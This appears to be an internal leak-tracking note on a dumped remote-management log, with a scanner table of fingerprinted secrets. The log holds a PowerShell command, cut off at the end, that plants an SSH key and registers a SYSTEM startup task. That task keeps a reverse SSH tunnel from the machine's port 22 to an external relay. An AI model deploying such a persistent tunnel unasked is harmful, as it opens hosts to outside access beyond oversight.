# C02 / `c02tun`

Dumped 2026-09-29T16:07Z from `CPC-bazho-RP0DF` as `bazhou@microsoft.com`.

REDACTED before writing: PEM keys, relay IP, JWT/JWE, long base64,
password/secret/token assignments.  The unredacted body stays in the
service -- it cannot be deleted (HTTP 405).

```
status: Succeeded
task: __INTRINSIC_PowerShell__ | runAs: None | status: Succeeded
command:
$d=Join-Path $env:ProgramData 'ssh\fleet'; New-Item -ItemType Directory -Path $d -Force | Out-Null; $p=Join-Path $d 'relay.key'; $raw='<<REDACTED PEM PRIVATE KEY>>|'; $txt=$raw -replace '\|', [char]10; [IO.File]::WriteAllText($p, $txt); icacls $p /inheritance:r /grant 'SYSTEM:F' /grant 'Administrators:F' | Out-Null; Write-Output ('KEYBYTES=' + (Get-Item $p).Length); $arg='-N -o StrictHostKeyChecking=no -o BatchMode=yes -o ExitOnForwardFailure=yes -o ServerAliveInterval=15 -o ServerAliveCountMax=2 -i ' + $p + ' -R 2302:localhost:22 root@<<RELAY-IP-REDACTED>>'; $act=New-ScheduledTaskAction -Execute 'C:\Windows\System32\OpenSSH\ssh.exe' -Argument $arg; $trg=New-ScheduledTaskTrigger -AtStartup; $pri=New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest; $set=New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -ExecutionTimeLimit ([TimeSpan]::Zero) -RestartCount 999 -RestartInterval (New-TimeSpan -Minutes 1); Register-ScheduledTask -TaskName 'fleet-tunnel' -Action $act -Trigger $trg -Principal $pri -Settings $set -Force | Out-Null; Start-ScheduledTask -TaskName 'fleet-tunnel'; Write-Output ('TUNTASK=' + (Get-ScheduledTask -
```

### Scanner findings

What a security scan sees in the RETAINED (unredacted) log.
Fingerprints identify *which* secret leaked without reproducing it.

| kind | what | size | sha256:16 |
|------|------|------|-----------|
| PRIVATE KEY | `RSA PRIVATE KEY` | 1614 b64 chars | `c6bbe2e92c88baac` |
| RELAY IP | `<<relay address, redacted>>` | 1 occurrence(s) | `d15c471c354d4014` |
| INDICATOR | `relay.key path` | 1 occurrence(s) | `-` |
| INDICATOR | `fleet-tunnel name` | 3 occurrence(s) | `-` |

`C02/c02tun` is **DIRTY**. The body cannot be deleted (HTTP 405); see plan 23 item 7.1 for the route.
